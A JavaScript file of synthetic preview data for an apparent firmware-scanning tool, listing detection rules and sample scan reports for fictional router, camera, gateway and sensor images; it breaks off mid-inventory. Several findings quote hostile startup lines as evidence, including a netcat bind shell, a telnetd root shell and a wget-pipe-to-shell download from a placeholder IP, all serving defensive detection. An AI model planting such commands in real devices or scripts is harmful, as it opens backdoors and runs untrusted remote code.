// Sample data for preview mode. Synthetic: no real firmware, device or credential.
// Shapes match what the pages expect from the server. Safe to delete once the backend is connected.
export const DEMO_DATA = {
 "engine": {
  "name": "firmwarelens-engine",
  "version": "sample-data",
  "ruleset": "2026.11.1"
 },
 "rules": [
  {
   "id": "MAN-001",
   "name": "File differs from manifest hash",
   "category": "manifest",
   "severity": "high",
   "confidence": "high",
   "description": "A file's SHA-256 does not match the value declared in manifest.json."
  },
  {
   "id": "MAN-002",
   "name": "File not listed in manifest",
   "category": "manifest",
   "severity": "low",
   "confidence": "high",
   "description": "The snapshot contains a file that manifest.json does not declare."
  },
  {
   "id": "ENT-001",
   "name": "Packed-looking binary",
   "category": "entropy",
   "severity": "medium",
   "confidence": "medium",
   "description": "A binary has entropy at or above the threshold and is not a known compressed format."
  },
  {
   "id": "STR-001",
   "name": "Hard-coded public IP address",
   "category": "strings",
   "severity": "low",
   "confidence": "medium",
   "description": "A script or config refers to a fixed public IP address."
  },
  {
   "id": "STR-002",
   "name": "Plain HTTP URL",
   "category": "strings",
   "severity": "info",
   "confidence": "medium",
   "description": "A file refers to an http:// address, which is not encrypted in transit."
  },
  {
   "id": "SEC-001",
   "name": "Private key in image",
   "category": "secrets",
   "severity": "critical",
   "confidence": "high",
   "description": "A PEM private key block is stored in the firmware."
  },
  {
   "id": "SEC-002",
   "name": "Hard-coded password or token",
   "category": "secrets",
   "severity": "high",
   "confidence": "medium",
   "description": "A password, secret, token or API key is assigned a literal value."
  },
  {
   "id": "SEC-003",
   "name": "Cloud access key",
   "category": "secrets",
   "severity": "high",
   "confidence": "high",
   "description": "A string matches the format of a cloud provider access key id."
  },
  {
   "id": "CRED-001",
   "name": "Account with empty password",
   "category": "credentials",
   "severity": "critical",
   "confidence": "high",
   "description": "An account in passwd or shadow has no password set."
  },
  {
   "id": "CRED-002",
   "name": "Weak password hash",
   "category": "credentials",
   "severity": "high",
   "confidence": "high",
   "description": "An account uses a DES or MD5 password hash, which is quick to crack."
  },
  {
   "id": "CFG-001",
   "name": "SSH root login allowed",
   "category": "config",
   "severity": "medium",
   "confidence": "high",
   "description": "sshd_config sets PermitRootLogin yes."
  },
  {
   "id": "CFG-002",
   "name": "SSH empty passwords allowed",
   "category": "config",
   "severity": "high",
   "confidence": "high",
   "description": "sshd_config sets PermitEmptyPasswords yes."
  },
  {
   "id": "CFG-003",
   "name": "Telnet service enabled",
   "category": "config",
   "severity": "high",
   "confidence": "high",
   "description": "inetd.conf starts a telnet service."
  },
  {
   "id": "START-001",
   "name": "Remote shell started at boot",
   "category": "startup",
   "severity": "high",
   "confidence": "high",
   "description": "A startup script launches telnetd or a listening netcat shell."
  },
  {
   "id": "START-002",
   "name": "Download and run at boot",
   "category": "startup",
   "severity": "critical",
   "confidence": "high",
   "description": "A startup script downloads a file and runs it."
  },
  {
   "id": "START-003",
   "name": "Program run from a writable folder at boot",
   "category": "startup",
   "severity": "medium",
   "confidence": "medium",
   "description": "A startup script runs a program from /tmp, /var/tmp or /dev/shm."
  }
 ],
 "config": {
  "version": 2,
  "config": {
   "entropy_threshold": 8.0,
   "entropy_min_bytes": 1024,
   "level_thresholds": {
    "medium": 20,
    "high": 45,
    "critical": 70
   },
   "severity_weights": {
    "info": 0,
    "low": 3,
    "medium": 10,
    "high": 20,
    "critical": 35
   },
   "max_hits_per_rule": 3,
   "disabled_rules": [],
   "limits": {
    "max_upload_mb": 20,
    "max_files": 2000,
    "max_unpacked_mb": 100,
    "max_file_mb": 25,
    "max_ratio": 200
   }
  },
  "updated_at": "2026-11-25T14:02:20Z",
  "updated_by": "admin"
 },
 "users": [
  {
   "id": 1,
   "username": "admin",
   "role": "admin",
   "active": true,
   "created_at": "2026-11-20T08:00:00Z"
  },
  {
   "id": 2,
   "username": "analyst",
   "role": "analyst",
   "active": true,
   "created_at": "2026-11-20T08:00:00Z"
  },
  {
   "id": 3,
   "username": "viewer",
   "role": "viewer",
   "active": true,
   "created_at": "2026-11-20T08:00:00Z"
  }
 ],
 "scans": [
  {
   "id": "6b01c344dbe5827bec3e711f9debb1e0",
   "label": "HomeRouter R1 v1.0.3",
   "filename": "clean_router.zip",
   "sha256": "c9227a12d313987d647ef296d86838baa3308fbbe8e4b5418ff71411e4fcbe73",
   "size_bytes": 13002,
   "uploaded_by": "analyst",
   "created_at": "2026-11-24T09:12:05Z",
   "status": "completed",
   "score": 0,
   "level": "low",
   "finding_count": 0,
   "config_version": 1,
   "result": {
    "status": "completed",
    "error": null,
    "stages": [
     {
      "key": "manifest",
      "name": "Manifest import",
      "status": "passed",
      "ms": 1.7,
      "detail": "9 files, manifest.json found and valid"
     },
     {
      "key": "inventory",
      "name": "File and type inventory",
      "status": "passed",
      "ms": 0.8,
      "detail": "9 files hashed, 3 file types"
     },
     {
      "key": "indicators",
      "name": "Entropy and string indicators",
      "status": "passed",
      "ms": 0.4,
      "detail": "0 indicators, 0 suppressed"
     },
     {
      "key": "checks",
      "name": "Credential and config checks",
      "status": "passed",
      "ms": 0.6,
      "detail": "0 findings, 0 suppressed"
     },
     {
      "key": "score",
      "name": "Risk score",
      "status": "passed",
      "ms": 0.0,
      "detail": "0 of 100, low"
     },
     {
      "key": "report",
      "name": "Evidence report",
      "status": "passed",
      "ms": 0.0,
      "detail": "0 findings with evidence, ready to export"
     }
    ],
    "engine": {
     "name": "firmwarelens-engine",
     "version": "sample-data",
     "ruleset": "2026.11.1"
    },
    "config": {
     "entropy_threshold": 7.2,
     "entropy_min_bytes": 1024,
     "level_thresholds": {
      "medium": 20,
      "high": 45,
      "critical": 70
     },
     "severity_weights": {
      "info": 0,
      "low": 3,
      "medium": 10,
      "high": 20,
      "critical": 35
     },
     "max_hits_per_rule": 3,
     "disabled_rules": [],
     "limits": {
      "max_upload_mb": 20,
      "max_files": 2000,
      "max_unpacked_mb": 100,
      "max_file_mb": 25,
      "max_ratio": 200
     }
    },
    "config_version": 1,
    "manifest": {
     "declared": true,
     "name": "HomeRouter R1",
     "vendor": "Example Networks",
     "version": "1.0.3",
     "declared_files": 8,
     "file_count": 9,
     "total_bytes": 12070,
     "skipped": []
    },
    "inventory": [
     {
      "path": "bin/busybox",
      "size": 5350,
      "sha256": "8ad49332b358a7d85af46715817cdb68ec7e2176a90d8386257a1b16aa2712d2",
      "type": "elf",
      "category": "executable",
      "entropy": 3.905
     },
     {
      "path": "etc/hostname",
      "size": 7,
      "sha256": "c98373c1abef78070f6beef6b4ae4fbf3de348dac280195c7f93441920584af9",
      "type": "text",
      "category": "config",
      "entropy": 2.522
     },
     {
      "path": "etc/init.d/rcS",
      "size": 40,
      "sha256": "9798d1d3b14ed6ef140a5951deb71bcc3fb342b7ff661df4d4d2e4219f7838ac",
      "type": "script",
      "category": "startup",
      "entropy": 4.215
     },
     {
      "path": "etc/passwd",
      "size": 71,
      "sha256": "1495b44255617fda7128cf07a7b3350be7992e25ed128c3e4107ce51a13dbbc2",
      "type": "text",
      "category": "config",
      "entropy": 4.104
     },
     {
      "path": "etc/shadow",
      "size": 127,
      "sha256": "ffc25c008df99aa698bf491e516ff511287952b197c2c5c9e0ea48e18049987b",
      "type": "text",
      "category": "config",
      "entropy": 5.385
     },
     {
      "path": "etc/ssh/sshd_config",
      "size": 70,
      "sha256": "7a9a76453b6490eb1126476abdef16574d4b126748ba2b611800bdab964af29c",
      "type": "text",
      "category": "config",
      "entropy": 4.252
     },
     {
      "path": "manifest.json",
      "size": 1112,
      "sha256": "22e9b39885c225724caa1127f0a55ff3dc7005a10a860285084786e32d260707",
      "type": "text",
      "category": "manifest",
      "entropy": 4.737
     },
     {
      "path": "sbin/httpd",
      "size": 5238,
      "sha256": "92db7445b501b7415206d1170d7aec28b9eaf035349298f2fbae376e2cacada5",
      "type": "elf",
      "category": "executable",
      "entropy": 3.889
     },
     {
      "path": "www/index.html",
      "size": 55,
      "sha256": "77181af3efb301c422fb9ce56021b831375bc6e9f2d8f45607ac4b6761b26b3e",
      "type": "text",
      "category": "other",
      "entropy": 4.177
     }
    ],
    "findings": [],
    "suppressed": [],
    "score": {
     "value": 0,
     "raw_points": 0,
     "level": "low",
     "breakdown": [],
     "recommended_action": "No blocking issues. File the report with the firmware record.",
     "method": "Each finding adds its severity weight; at most 3 findings per rule count; the total is capped at 100."
    },
    "timing_ms": 4.6
   }
  },
  {
   "id": "c4b887415867511379218b2aeb2e7daf",
   "label": "DoorCam C2 v2.4.0",
   "filename": "secrets_camera.zip",
   "sha256": "4c0ef2a4b3865395c16f50f14c9377e16a3aca9084d98203fc2815dbbcb906e7",
   "size_bytes": 19142,
   "uploaded_by": "analyst",
   "created_at": "2026-11-24T09:15:41Z",
   "status": "completed",
   "score": 100,
   "level": "critical",
   "finding_count": 8,
   "config_version": 1,
   "result": {
    "status": "completed",
    "error": null,
    "stages": [
     {
      "key": "manifest",
      "name": "Manifest import",
      "status": "passed",
      "ms": 0.9,
      "detail": "12 files, manifest.json found and valid"
     },
     {
      "key": "inventory",
      "name": "File and type inventory",
      "status": "passed",
      "ms": 1.0,
      "detail": "12 files hashed, 3 file types"
     },
     {
      "key": "indicators",
      "name": "Entropy and string indicators",
      "status": "passed",
      "ms": 0.5,
      "detail": "0 indicators, 0 suppressed"
     },
     {
      "key": "checks",
      "name": "Credential and config checks",
      "status": "passed",
      "ms": 0.7,
      "detail": "8 findings, 0 suppressed"
     },
     {
      "key": "score",
      "name": "Risk score",
      "status": "passed",
      "ms": 0.0,
      "detail": "100 of 100, critical"
     },
     {
      "key": "report",
      "name": "Evidence report",
      "status": "passed",
      "ms": 0.0,
      "detail": "8 findings with evidence, ready to export"
     }
    ],
    "engine": {
     "name": "firmwarelens-engine",
     "version": "sample-data",
     "ruleset": "2026.11.1"
    },
    "config": {
     "entropy_threshold": 7.2,
     "entropy_min_bytes": 1024,
     "level_thresholds": {
      "medium": 20,
      "high": 45,
      "critical": 70
     },
     "severity_weights": {
      "info": 0,
      "low": 3,
      "medium": 10,
      "high": 20,
      "critical": 35
     },
     "max_hits_per_rule": 3,
     "disabled_rules": [],
     "limits": {
      "max_upload_mb": 20,
      "max_files": 2000,
      "max_unpacked_mb": 100,
      "max_file_mb": 25,
      "max_ratio": 200
     }
    },
    "config_version": 1,
    "manifest": {
     "declared": true,
     "name": "DoorCam C2",
     "vendor": "Example Vision",
     "version": "2.4.0",
     "declared_files": 11,
     "file_count": 12,
     "total_bytes": 17884,
     "skipped": []
    },
    "inventory": [
     {
      "path": "bin/busybox",
      "size": 5350,
      "sha256": "8ad49332b358a7d85af46715817cdb68ec7e2176a90d8386257a1b16aa2712d2",
      "type": "elf",
      "category": "executable",
      "entropy": 3.905
     },
     {
      "path": "etc/camera.conf",
      "size": 115,
      "sha256": "caa6a78424cbe736d8a644e9ea58b2ae4076719f4a6e2f7d02c4c6eec591f0c9",
      "type": "text",
      "category": "config",
      "entropy": 5.085
     },
     {
      "path": "etc/hostname",
      "size": 7,
      "sha256": "c98373c1abef78070f6beef6b4ae4fbf3de348dac280195c7f93441920584af9",
      "type": "text",
      "category": "config",
      "entropy": 2.522
     },
     {
      "path": "etc/init.d/rcS",
      "size": 40,
      "sha256": "9798d1d3b14ed6ef140a5951deb71bcc3fb342b7ff661df4d4d2e4219f7838ac",
      "type": "script",
      "category": "startup",
      "entropy": 4.215
     },
     {
      "path": "etc/passwd",
      "size": 71,
      "sha256": "1495b44255617fda7128cf07a7b3350be7992e25ed128c3e4107ce51a13dbbc2",
      "type": "text",
      "category": "config",
      "entropy": 4.104
     },
     {
      "path": "etc/shadow",
      "size": 90,
      "sha256": "cbc2d3e18445647708349fc459b1a4deb6e85b63775db32738e57502bb63160f",
      "type": "text",
      "category": "config",
      "entropy": 4.238
     },
     {
      "path": "etc/ssh/sshd_config",
      "size": 45,
      "sha256": "5de4a0cf8c66113a5e02ab10c479c5e108db375f32cf102659fe948055a060bc",
      "type": "text",
      "category": "config",
      "entropy": 4.083
     },
     {
      "path": "etc/ssl/device.key",
      "size": 123,
      "sha256": "8d0e5542ec8c52d82bc1efc8e2d191a206f806c7d8c4f3ab0804053e1c501a4d",
      "type": "text",
      "category": "config",
      "entropy": 4.642
     },
     {
      "path": "manifest.json",
      "size": 1498,
      "sha256": "da97de805f4b461b11b86f89cd3419ad4883cd2f3d9cf39a38e9d3be9dce5215",
      "type": "text",
      "category": "manifest",
      "entropy": 4.724
     },
     {
      "path": "sbin/httpd",
      "size": 5238,
      "sha256": "92db7445b501b7415206d1170d7aec28b9eaf035349298f2fbae376e2cacada5",
      "type": "elf",
      "category": "executable",
      "entropy": 3.889
     },
     {
      "path": "usr/bin/uploader",
      "size": 5252,
      "sha256": "47d9c618f294fe8688094b853dcbe722fad79909844bdeeab7b3cd03db162e0d",
      "type": "elf",
      "category": "executable",
      "entropy": 3.906
     },
     {
      "path": "www/index.html",
      "size": 55,
      "sha256": "77181af3efb301c422fb9ce56021b831375bc6e9f2d8f45607ac4b6761b26b3e",
      "type": "text",
      "category": "other",
      "entropy": 4.177
     }
    ],
    "findings": [
     {
      "rule_id": "SEC-002",
      "rule_name": "Hard-coded password or token",
      "category": "secrets",
      "severity": "high",
      "confidence": "medium",
      "path": "etc/camera.conf",
      "line": 3,
      "evidence": "admin_password=Su****** (16 chars)",
      "reason": "'admin_password' is assigned a literal value in the image.",
      "recommendation": "Move the secret out of the image and rotate it.",
      "id": "F001"
     },
     {
      "rule_id": "SEC-002",
      "rule_name": "Hard-coded password or token",
      "category": "secrets",
      "severity": "high",
      "confidence": "medium",
      "path": "etc/camera.conf",
      "line": 4,
      "evidence": "api_key=fl****** (24 chars)",
      "reason": "'api_key' is assigned a literal value in the image.",
      "recommendation": "Move the secret out of the image and rotate it.",
      "id": "F002"
     },
     {
      "rule_id": "CRED-001",
      "rule_name": "Account with empty password",
      "category": "credentials",
      "severity": "critical",
      "confidence": "high",
      "path": "etc/shadow",
      "line": 1,
      "evidence": "root:<empty>",
      "reason": "Account 'root' has an empty password field.",
      "recommendation": "Lock the account or set a unique password at provisioning.",
      "id": "F003"
     },
     {
      "rule_id": "CRED-002",
      "rule_name": "Weak password hash",
      "category": "credentials",
      "severity": "high",
      "confidence": "high",
      "path": "etc/shadow",
      "line": 2,
      "evidence": "support:$1$******",
      "reason": "Account 'support' uses an MD5 password hash.",
      "recommendation": "Use SHA-512 or yescrypt hashes and unique per-device passwords.",
      "id": "F004"
     },
     {
      "rule_id": "CFG-001",
      "rule_name": "SSH root login allowed",
      "category": "config",
      "severity": "medium",
      "confidence": "high",
      "path": "etc/ssh/sshd_config",
      "line": 1,
      "evidence": "PermitRootLogin yes",
      "reason": "Root can sign in over SSH with a password.",
      "recommendation": "Set PermitRootLogin to no or prohibit-password.",
      "id": "F005"
     },
     {
      "rule_id": "CFG-002",
      "rule_name": "SSH empty passwords allowed",
      "category": "config",
      "severity": "high",
      "confidence": "high",
      "path": "etc/ssh/sshd_config",
      "line": 2,
      "evidence": "PermitEmptyPasswords yes",
      "reason": "SSH accepts accounts that have no password.",
      "recommendation": "Set PermitEmptyPasswords to no.",
      "id": "F006"
     },
     {
      "rule_id": "SEC-001",
      "rule_name": "Private key in image",
      "category": "secrets",
      "severity": "critical",
      "confidence": "high",
      "path": "etc/ssl/device.key",
      "line": 1,
      "evidence": "-----BEGIN RSA PRIVATE KEY-----",
      "reason": "A PEM private key header was found.",
      "recommendation": "Remove the key and rotate it. Every device with this image shares it.",
      "id": "F007"
     },
     {
      "rule_id": "SEC-003",
      "rule_name": "Cloud access key",
      "category": "secrets",
      "severity": "high",
      "confidence": "high",
      "path": "usr/bin/uploader",
      "line": null,
      "evidence": "AKIA************1234",
      "reason": "The string has the format of a cloud access key id.",
      "recommendation": "Revoke the key and issue per-device credentials.",
      "id": "F008"
     }
    ],
    "suppressed": [],
    "score": {
     "value": 100,
     "raw_points": 180,
     "level": "critical",
     "breakdown": [
      {
       "rule_id": "SEC-002",
       "rule_name": "Hard-coded password or token",
       "severity": "high",
       "hits": 2,
       "counted": 2,
       "points": 40
      },
      {
       "rule_id": "CRED-001",
       "rule_name": "Account with empty password",
       "severity": "critical",
       "hits": 1,
       "counted": 1,
       "points": 35
      },
      {
       "rule_id": "SEC-001",
       "rule_name": "Private key in image",
       "severity": "critical",
       "hits": 1,
       "counted": 1,
       "points": 35
      },
      {
       "rule_id": "CFG-002",
       "rule_name": "SSH empty passwords allowed",
       "severity": "high",
       "hits": 1,
       "counted": 1,
       "points": 20
      },
      {
       "rule_id": "CRED-002",
       "rule_name": "Weak password hash",
       "severity": "high",
       "hits": 1,
       "counted": 1,
       "points": 20
      },
      {
       "rule_id": "SEC-003",
       "rule_name": "Cloud access key",
       "severity": "high",
       "hits": 1,
       "counted": 1,
       "points": 20
      },
      {
       "rule_id": "CFG-001",
       "rule_name": "SSH root login allowed",
       "severity": "medium",
       "hits": 1,
       "counted": 1,
       "points": 10
      }
     ],
     "recommended_action": "Reject the image. Treat exposed secrets and credentials as compromised.",
     "method": "Each finding adds its severity weight; at most 3 findings per rule count; the total is capped at 100."
    },
    "timing_ms": 4.0
   }
  },
  {
   "id": "85961c6be2cfc730781518508f58b9cd",
   "label": "FieldGateway G7 v0.9.1",
   "filename": "startup_gateway.zip",
   "sha256": "6daa4ed985d70bcf50dbdcf90c9437ff262844a0b472210ffa4dbeca12729444",
   "size_bytes": 13697,
   "uploaded_by": "analyst",
   "created_at": "2026-11-24T09:21:17Z",
   "status": "completed",
   "score": 100,
   "level": "critical",
   "finding_count": 7,
   "config_version": 1,
   "result": {
    "status": "completed",
    "error": null,
    "stages": [
     {
      "key": "manifest",
      "name": "Manifest import",
      "status": "passed",
      "ms": 0.8,
      "detail": "11 files, manifest.json found and valid"
     },
     {
      "key": "inventory",
      "name": "File and type inventory",
      "status": "passed",
      "ms": 0.7,
      "detail": "11 files hashed, 3 file types"
     },
     {
      "key": "indicators",
      "name": "Entropy and string indicators",
      "status": "passed",
      "ms": 0.4,
      "detail": "1 indicators, 1 suppressed"
     },
     {
      "key": "checks",
      "name": "Credential and config checks",
      "status": "passed",
      "ms": 0.5,
      "detail": "5 findings, 0 suppressed"
     },
     {
      "key": "score",
      "name": "Risk score",
      "status": "passed",
      "ms": 0.0,
      "detail": "100 of 100, critical"
     },
     {
      "key": "report",
      "name": "Evidence report",
      "status": "passed",
      "ms": 0.0,
      "detail": "7 findings with evidence, ready to export"
     }
    ],
    "engine": {
     "name": "firmwarelens-engine",
     "version": "sample-data",
     "ruleset": "2026.11.1"
    },
    "config": {
     "entropy_threshold": 7.2,
     "entropy_min_bytes": 1024,
     "level_thresholds": {
      "medium": 20,
      "high": 45,
      "critical": 70
     },
     "severity_weights": {
      "info": 0,
      "low": 3,
      "medium": 10,
      "high": 20,
      "critical": 35
     },
     "max_hits_per_rule": 3,
     "disabled_rules": [],
     "limits": {
      "max_upload_mb": 20,
      "max_files": 2000,
      "max_unpacked_mb": 100,
      "max_file_mb": 25,
      "max_ratio": 200
     }
    },
    "config_version": 1,
    "manifest": {
     "declared": true,
     "name": "FieldGateway G7",
     "vendor": "Example Industrial",
     "version": "0.9.1",
     "declared_files": 10,
     "file_count": 11,
     "total_bytes": 12543,
     "skipped": []
    },
    "inventory": [
     {
      "path": "bin/busybox",
      "size": 5350,
      "sha256": "8ad49332b358a7d85af46715817cdb68ec7e2176a90d8386257a1b16aa2712d2",
      "type": "elf",
      "category": "executable",
      "entropy": 3.905
     },
     {
      "path": "etc/hostname",
      "size": 7,
      "sha256": "c98373c1abef78070f6beef6b4ae4fbf3de348dac280195c7f93441920584af9",
      "type": "text",
      "category": "config",
      "entropy": 2.522
     },
     {
      "path": "etc/inetd.conf",
      "size": 56,
      "sha256": "c1c473de61eccb8eaf39a5a4c89c5f0a84cf41d7e9f638e0b1e831d17c348da7",
      "type": "text",
      "category": "config",
      "entropy": 3.847
     },
     {
      "path": "etc/init.d/S99monitor",
      "size": 37,
      "sha256": "aebe9d42bd368b28eaa46c48e3bbd7e0abdc8f09ed97ffcbbc0e94bb19f72445",
      "type": "script",
      "category": "startup",
      "entropy": 3.831
     },
     {
      "path": "etc/init.d/rcS",
      "size": 153,
      "sha256": "363e76d139cf91842d341b1573b8299a80324c16ef1ed913596b2dc06ea70607",
      "type": "script",
      "category": "startup",
      "entropy": 4.709
     },
     {
      "path": "etc/passwd",
      "size": 71,
      "sha256": "1495b44255617fda7128cf07a7b3350be7992e25ed128c3e4107ce51a13dbbc2",
      "type": "text",
      "category": "config",
      "entropy": 4.104
     },
     {
      "path": "etc/shadow",
      "size": 127,
      "sha256": "ffc25c008df99aa698bf491e516ff511287952b197c2c5c9e0ea48e18049987b",
      "type": "text",
      "category": "config",
      "entropy": 5.385
     },
     {
      "path": "etc/ssh/sshd_config",
      "size": 70,
      "sha256": "7a9a76453b6490eb1126476abdef16574d4b126748ba2b611800bdab964af29c",
      "type": "text",
      "category": "config",
      "entropy": 4.252
     },
     {
      "path": "manifest.json",
      "size": 1379,
      "sha256": "ab17e4504ef5e60f802c994309301de6d62191e4ca8e0af641722d3e2b91fc86",
      "type": "text",
      "category": "manifest",
      "entropy": 4.732
     },
     {
      "path": "sbin/httpd",
      "size": 5238,
      "sha256": "92db7445b501b7415206d1170d7aec28b9eaf035349298f2fbae376e2cacada5",
      "type": "elf",
      "category": "executable",
      "entropy": 3.889
     },
     {
      "path": "www/index.html",
      "size": 55,
      "sha256": "77181af3efb301c422fb9ce56021b831375bc6e9f2d8f45607ac4b6761b26b3e",
      "type": "text",
      "category": "other",
      "entropy": 4.177
     }
    ],
    "findings": [
     {
      "rule_id": "MAN-001",
      "rule_name": "File differs from manifest hash",
      "category": "manifest",
      "severity": "high",
      "confidence": "high",
      "path": "etc/init.d/rcS",
      "line": null,
      "evidence": "declared 751e83878b20f7d9... actual 363e76d139cf9184...",
      "reason": "The file's SHA-256 does not match the manifest, so it changed after the manifest was made.",
      "recommendation": "Find out why the file changed after the manifest was written.",
      "id": "F001"
     },
     {
      "rule_id": "STR-002",
      "rule_name": "Plain HTTP URL",
      "category": "strings",
      "severity": "info",
      "confidence": "medium",
      "path": "etc/init.d/rcS",
      "line": 5,
      "evidence": "http://203.0.113.50/update.sh",
      "reason": "The address uses http://, so traffic to it is not encrypted.",
      "recommendation": "Prefer HTTPS for update and telemetry endpoints.",
      "id": "F002"
     },
     {
      "rule_id": "CFG-003",
      "rule_name": "Telnet service enabled",
      "category": "config",
      "severity": "high",
      "confidence": "high",
      "path": "etc/inetd.conf",
      "line": 1,
      "evidence": "telnet stream tcp nowait root /usr/sbin/telnetd telnetd",
      "reason": "inetd starts a telnet service, which sends passwords in clear text.",
      "recommendation": "Remove the telnet entry; use SSH if remote access is needed.",
      "id": "F003"
     },
     {
      "rule_id": "START-001",
      "rule_name": "Remote shell started at boot",
      "category": "startup",
      "severity": "high",
      "confidence": "high",
      "path": "etc/init.d/S99monitor",
      "line": 2,
      "evidence": "nc -l -p 4444 -e /bin/sh &",
      "reason": "The script opens a remote shell every time the device boots.",
      "recommendation": "Remove the line from the startup script.",
      "id": "F004"
     },
     {
      "rule_id": "START-001",
      "rule_name": "Remote shell started at boot",
      "category": "startup",
      "severity": "high",
      "confidence": "high",
      "path": "etc/init.d/rcS",
      "line": 4,
      "evidence": "telnetd -l /bin/sh -p 2323 &",
      "reason": "The script opens a remote shell every time the device boots.",
      "recommendation": "Remove the line from the startup script.",
      "id": "F005"
     },
     {
      "rule_id": "START-002",
      "rule_name": "Download and run at boot",
      "category": "startup",
      "severity": "critical",
      "confidence": "high",
      "path": "etc/init.d/rcS",
      "line": 5,
      "evidence": "wget http://203.0.113.50/update.sh -O - | sh",
      "reason": "The script downloads a file and runs it at boot.",
      "recommendation": "Remove the line. Code should only come from the signed image.",
      "id": "F006"
     },
     {
      "rule_id": "START-003",
      "rule_name": "Program run from a writable folder at boot",
      "category": "startup",
      "severity": "medium",
      "confidence": "medium",
      "path": "etc/init.d/rcS",
      "line": 6,
      "evidence": "/tmp/agent &",
      "reason": "The script runs a program from a folder any process can write to.",
      "recommendation": "Run programs only from read-only parts of the image.",
      "id": "F007"
     }
    ],
    "suppressed": [
     {
      "rule_id": "STR-001",
      "rule_name": "Hard-coded public IP address",
      "path": "etc/init.d/rcS",
      "line": 5,
      "reason": "203.0.113.50 is a private, local or reserved address"
     }
    ],
    "score": {
     "value": 100,
     "raw_points": 125,
     "level": "critical",
     "breakdown": [
      {
       "rule_id": "START-001",
       "rule_name": "Remote shell started at boot",
       "severity": "high",
       "hits": 2,
       "counted": 2,
       "points": 40
      },
      {
       "rule_id": "START-002",
       "rule_name": "Download and run at boot",
       "severity": "critical",
       "hits": 1,
       "counted": 1,
       "points": 35
      },
      {
       "rule_id": "CFG-003",
       "rule_name": "Telnet service enabled",
       "severity": "high",
       "hits": 1,
       "counted": 1,
       "points": 20
      },
      {
       "rule_id": "MAN-001",
       "rule_name": "File differs from manifest hash",
       "severity": "high",
       "hits": 1,
       "counted": 1,
       "points": 20
      },
      {
       "rule_id": "START-003",
       "rule_name": "Program run from a writable folder at boot",
       "severity": "medium",
       "hits": 1,
       "counted": 1,
       "points": 10
      },
      {
       "rule_id": "STR-002",
       "rule_name": "Plain HTTP URL",
       "severity": "info",
       "hits": 1,
       "counted": 1,
       "points": 0
      }
     ],
     "recommended_action": "Reject the image. Treat exposed secrets and credentials as compromised.",
     "method": "Each finding adds its severity weight; at most 3 findings per rule count; the total is capped at 100."
    },
    "timing_ms": 3.5
   }
  },
  {
   "id": "9c10e84ca14bf15c2d6765040f20719d",
   "label": "TempSensor S1 v3.1.0",
   "filename": "packed_sensor.zip",
   "sha256": "176dbd0721998b007fc96acfa260a7ddad418643383beae1dc1a08b906a1a927",
   "size_bytes": 41886,
   "uploaded_by": "analyst",
   "created_at": "2026-11-24T09:26:50Z",
   "status": "completed",
   "score": 20,
   "level": "medium",
   "finding_count": 2,
   "config_version": 1,
   "result": {
    "status": "completed",
    "error": null,
    "stages": [
     {
      "key": "manifest",
      "name": "Manifest import",
      "status": "passed",
      "ms": 0.9,
      "detail": "11 files, manifest.json found and valid"
     },
     {
      "key": "inventory",
      "name": "File and type inventory",
      "status": "passed",
      "ms": 1.5,
      "detail": "11 files hashed, 4 file types"
     },
     {
      "key": "indicators",
      "name": "Entropy and string indicators",
      "status": "passed",
      "ms": 0.7,
      "detail": "2 indicators, 0 suppressed"
     },
     {
      "key": "checks",
      "name": "Credential and config checks",
      "status": "passed",
      "ms": 0.7,
      "detail": "0 findings, 0 suppressed"
     },
     {
      "key": "score",
      "name": "Risk score",
      "status": "passed",
      "ms": 0.0,
      "detail": "20 of 100, medium"
     },
     {
      "key": "report",
      "name": "Evidence report",
      "status": "passed",
      "ms": 0.0,
      "detail": "2 findings with evidence, ready to export"
     }
    ],
    "engine": {
     "name": "firmwarelens-engine",
     "version": "sample-data",
     "ruleset": "2026.11.1"
    },
    "config": {
     "entropy_threshold": 7.2,
     "entropy_min_bytes": 1024,
     "level_thresholds": {
      "medium": 20,
      "high": 45,
      "critical": 70
     },
     "severity_weights": {
      "info": 0,
      "low": 3,
      "medium": 10,
      "high": 20,
      "critical": 35
     },
     "max_hits_per_rule": 3,
     "disabled_rules": [],
     "limits": {
      "max_upload_mb": 20,
      "max_files": 2000,
      "max_unpacked_mb": 100,
      "max_file_mb": 25,
      "max_ratio": 200
     }
    },
    "config_version": 1,
    "manifest": {
     "declared": true,
     "name": "TempSensor S1",
     "vendor": "Example Sensing",
     "version": "3.1.0",
     "declared_files": 10,
     "file_count": 11,
     "total_bytes": 40732,
     "skipped": []
    },
    "inventory": [
     {
      "path": "bin/busybox",
      "size": 5350,
      "sha256": "8ad49332b358a7d85af46715817cdb68ec7e2176a90d8386257a1b16aa2712d2",
      "type": "elf",
      "category": "executable",
      "entropy": 3.905
     },
     {
      "path": "etc/hostname",
      "size": 7,
      "sha256": "c98373c1abef78070f6beef6b4ae4fbf3de348dac280195c7f93441920584af9",
      "type": "text",
      "category": "config",
      "entropy": 2.522
     },
     {
      "path": "etc/init.d/rcS",
      "size": 40,
      "sha256": "9798d1d3b14ed6ef140a5951deb71bcc3fb342b7ff661df4d4d2e4219f7838ac",
      "type": "script",
      "category": "startup",
      "entropy": 4.215
     },
     {
      "path": "etc/passwd",
      "size": 71,
      "sha256": "1495b44255617fda7128cf07a7b3350be7992e25ed128c3e4107ce51a13dbbc2",
      "type": "text",
      "category": "config",
      "entropy": 4.104
     },
     {
      "path": "etc/shadow",
      "size": 127,
      "sha256": "ffc25c008df99aa698bf491e516ff511287952b197c2c5c9e0ea48e18049987b",
      "type": "text",
      "category": "config",
      "entropy": 5.385
     },
     {
      "path": "etc/ssh/sshd_config",
      "size": 70,
      "sha256": "7a9a76453b6490eb1126476abdef16574d4b126748ba2b611800bdab964af29c",
      "type": "text",
      "category": "config",
      "entropy": 4.252
     },
     {
      "path": "lib/modules/blob.bin",
      "size": 12000,
      "sha256": "1b584c3adbc9e598d197d3ea9c3c011cca9431cd03e72431fcf631e9c2b86dca",
      "type": "binary",
      "category": "data",
      "entropy": 7.984
     },
     {
      "path": "manifest.json",
      "size": 1374,
      "sha256": "c7f6e41c0ba44fd66f773dd97bd28f63a86f1ee34eae61879c6099a4a1ab2520",
      "type": "text",
      "category": "manifest",
      "entropy": 4.729
     },
     {
      "path": "sbin/httpd",
      "size": 5238,
      "sha256": "92db7445b501b7415206d1170d7aec28b9eaf035349298f2fbae376e2cacada5",
      "type": "elf",
      "category": "executable",
      "entropy": 3.889
     },
     {
      "path": "usr/bin/sensord",
      "size": 16400,
      "sha256": "b30d4ef453e174ef46e8ebd7f08ea48deb8b46db1ab97ba30c182d26c5de20ef",
      "type": "elf",
      "category": "executable",
      "entropy": 7.989
     },
     {
      "path": "www/index.html",
      "size": 55,
